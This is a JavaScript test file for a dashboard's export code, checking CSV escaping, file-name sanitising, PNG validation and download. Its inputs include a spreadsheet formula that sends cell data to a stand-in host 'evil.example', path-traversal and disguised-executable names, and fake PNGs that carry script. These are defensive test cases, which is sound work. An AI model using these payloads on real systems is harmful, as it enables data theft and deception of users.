import test from 'node:test';
import assert from 'node:assert/strict';
import { toCsv, fileName, pngBytes, saveFile } from '../src/export.js';
import { createDashboard } from '../src/dashboard.js';

const BOM = '\uFEFF';
// The smallest PNG there is: one transparent pixel
const PIXEL = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==';

test('toCsv: a byte order mark, the columns in the given order, \\r\\n line ends', () => {
  const rows = [{ revenue: 10, store: 'Lyon', city: 'Lyon 3' }, { revenue: 20, store: 'Paris', city: 'Paris 11' }];
  assert.equal(toCsv(rows, ['store', 'city', 'revenue']), `${BOM}store,city,revenue\r\nLyon,Lyon 3,10\r\nParis,Paris 11,20\r\n`);
  assert.equal(toCsv([], ['store']), `${BOM}store\r\n`);
});

test('toCsv: the header uses the labels of the answer, else the alias, else the name', () => {
  const csv = toCsv([{ store: 'a', 'sum(revenue) as Revenue': 1, 'count(*)': 2 }], ['store', 'sum(revenue) as Revenue', 'count(*)'], { labels: { store: 'Magasin' } });
  assert.equal(csv.split('\r\n')[0], `${BOM}Magasin,Revenue,count(*)`);
});

test('toCsv: quotes, commas and line breaks are escaped', () => {
  const csv = toCsv([{ a: 'say "hi"', b: 'x,y', c: 'two\nlines', d: 'plain é ü 日本' }], ['a', 'b', 'c', 'd']);
  assert.equal(csv.split('\r\n')[1] + '\r\n' + csv.split('\r\n')[2], '"say ""hi""","x,y","two\nlines",plain é ü 日本\r\n');
  assert.equal(toCsv([{ a: 1 }], ['a, "b"']).split('\r\n')[0], `${BOM}"a, ""b"""`);
});

test('toCsv: raw values, not formatted ones; dates as YYYY-MM-DD; nulls as empty', () => {
  const rows = [{
    float: 1234.5, negative: -12, big: 12345678901234567890n, yes: true, nothing: null, missing: undefined, nan: NaN,
    date: new Date('2026-03-15T00:00:00Z'), time: new Date('2026-03-15T13:45:30.123Z'), iso: '2026-03-15T00:00:00.000Z', day: '2026-03-15',
    object: { a: 1 },
  }];
  const csv = toCsv(rows, Object.keys(rows[0]));
  assert.equal(csv.split('\r\n')[1], '1234.5,-12,12345678901234567890,true,,,,2026-03-15,2026-03-15T13:45:30.123Z,2026-03-15,2026-03-15,"{""a"":1}"');
});

test('toCsv: a text cell that a spreadsheet would run as a formula gets an apostrophe; numbers are not touched', () => {
  const cells = (value) => toCsv([{ a: value }], ['a']).split('\r\n')[1];
  assert.equal(cells('=1+1'), "'=1+1");
  assert.equal(cells('=HYPERLINK("https://evil.example/?"&A1,"click")'), '"\'=HYPERLINK(""https://evil.example/?""&A1,""click"")"');
  assert.equal(cells('+33 6 00 00 00 00'), "'+33 6 00 00 00 00");
  assert.equal(cells('-12'), "'-12");          // a text
  assert.equal(cells(-12), '-12');             // a number stays a number
  assert.equal(cells(-0.5), '-0.5');
  assert.equal(cells('@SUM(A1)'), "'@SUM(A1)");
  assert.equal(cells('\t=1+1'), "'\t=1+1");
  assert.equal(cells('\r=1+1'), '"\'\r=1+1"');
  assert.equal(cells('a=1'), 'a=1');           // only at the start
  // The header too: a label may come from the data
  assert.equal(toCsv([], ['=cmd()']), `${BOM}'=cmd()\r\n`);
});

test('fileName: letters, digits, "-" and "_", 80 characters at most, and the extension asked', () => {
  assert.equal(fileName('Revenue by region', 'csv'), 'revenue-by-region.csv');
  assert.equal(fileName('Chiffre d\'affaires (2026) : été', 'csv'), 'chiffre-d-affaires-2026-été.csv');
  assert.equal(fileName('sum(revenue) / count(*)', 'png'), 'sum-revenue-count.png');
  assert.equal(fileName('margin_rate', 'csv'), 'margin_rate.csv');
  assert.equal(fileName('', 'csv'), 'export.csv');
  assert.equal(fileName(null, 'csv'), 'export.csv');
  assert.equal(fileName('***', 'csv'), 'export.csv');
  assert.equal(fileName('x'.repeat(200), 'csv'), `${'x'.repeat(80)}.csv`);
  // No path, no second extension, no invisible character
  assert.equal(fileName('../../etc/passwd', 'csv'), 'etc-passwd.csv');
  assert.equal(fileName('C:\\Windows\\system32', 'csv'), 'c-windows-system32.csv');
  assert.equal(fileName('invoice.pdf.exe', 'csv'), 'invoice-pdf-exe.csv');
  assert.equal(fileName('photo\u202Egnp.exe', 'png'), 'photo-gnp-exe.png');  // right-to-left override
  assert.equal(fileName('a\u0000b\nc', 'csv'), 'a-b-c.csv');
  assert.equal(fileName('report', '.e/x\\e'), 'report.exe');
  assert.equal(fileName('report', ''), 'report');
});

test('fileName: no name of a Windows device, no letter that draws nothing, no half of a character', () => {
  // "con.csv" opens the console of Windows, whatever its extension
  for (const device of ['CON', 'prn', 'Aux', 'NUL', 'com1', 'LPT9', 'COM\u00B9', ' nul. ']) {
    assert.match(fileName(device, 'csv'), /^export-[a-z0-9]+\.csv$/, device);
  }
  assert.equal(fileName('console', 'csv'), 'console.csv');
  assert.equal(fileName('con 2026', 'csv'), 'con-2026.csv');
  // Hangul fillers are letters for Unicode and draw nothing: a name made of them would look empty
  assert.equal(fileName('\u3164\u3164\u115F\u1160\uFFA0', 'csv'), 'export.csv');
  assert.equal(fileName('a\u3164b\u200Bc\u00ADd', 'csv'), 'a-b-c-d.csv');
  // 80 characters, not 80 UTF-16 units: a character outside the basic plane is never cut in two
  const name = fileName(`x${'\u{20000}'.repeat(100)}`, 'csv');
  assert.equal(name, `x${'\u{20000}'.repeat(79)}.csv`);
  assert.equal(name.isWellFormed(), true);
  // A letter that becomes several when normalized cannot make the name longer
  assert.equal([...fileName('\uFDFA'.repeat(200), 'csv')].length <= 84, true);
});

test('pngBytes: the bytes of a PNG data URL, null for anything else', () => {
  const bytes = pngBytes(PIXEL);
  assert.deepEqual([...bytes.slice(0, 8)], [0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]);
  const encode = (text) => Buffer.from(text, 'latin1').toString('base64');
  for (const fake of [
    null, 42, '', 'hello',
    PIXEL.replace('image/png', 'image/svg+xml'),
    PIXEL.replace('image/png', 'text/html'),
    PIXEL.replace(';base64', ''),
    `${PIXEL}\n<script>`,
    'data:image/png;base64,',
    'data:image/png;base64,!!!!',
    `data:image/png;base64,${encode('<html><script>alert(1)</script></html>')}`,
    `data:image/png;base64,${encode('MZ\x90\x00 an executable')}`,
    `data:image/png;base64,${encode('\x89PNG\r\n\x1a\n')}`,                    // the signature and nothing after
    `data:image/png;base64,${encode('\x89PNG\r\n\x1a\n\x00\x00\x00\x0dJUNK')}`,  // no image header
  ]) {
    assert.equal(pngBytes(fake), null, String(fake).slice(0, 60));
  }
});

// A document that records the link `saveFile` clicks
function fakeDocument() {
  const clicked = [];
  const doc = {
    clicked,
    body: { append() {} },
    createElement: () => ({ click() { clicked.push({ href: this.href, download: this.download }); }, remove() {} }),
  };
  return doc;
}

test('saveFile: a Blob of the text (or of the bytes of the image), given to a link that is clicked', async () => {
  const doc = fakeDocument();
  saveFile({ name: 'a.csv', type: 'text/csv', content: `${BOM}é,1\r\n` }, doc);
  saveFile({ name: 'a.png', type: 'image/png', content: PIXEL }, doc);
  assert.deepEqual(doc.clicked.map((link) => link.download), ['a.csv', 'a.png']);
  const [csv, png] = await Promise.all(doc.clicked.map(async (link) => {
    const blob = await (await fetch(link.href)).blob();
    return { type: blob.type, bytes: new Uint8Array(await blob.arrayBuffer()) };
  }));
  assert.equal(csv.type, 'text/csv;charset=utf-8');
  assert.deepEqual([...csv.bytes.slice(0, 5)], [0xef, 0xbb, 0xbf, 0xc3, 0xa9]);  // the byte order mark, then "é" in UTF-8
  assert.equal(png.type, 'image/png');
  assert.deepEqual(png.bytes, pngBytes(PIXEL));
  assert.throws(() => saveFile({ name: 'a.png', type: 'image/png', content: '<html>' }, doc), /Not a PNG/);
});

test('dashboard.download exists only when the connector can save a file', async () => {
  const query = async () => ({ rows: [], meta: {} });
  assert.equal(createDashboard({ query }).dashboard.download, undefined);
  const saved = [];
  const { dashboard } = createDashboard({ query, download: (file) => saved.push(file) });
  await dashboard.download({ name: 'a.csv', type: 'text/csv', content: 'x' });
  assert.deepEqual(saved, [{ name: 'a.csv', type: 'text/csv', content: 'x' }]);
});
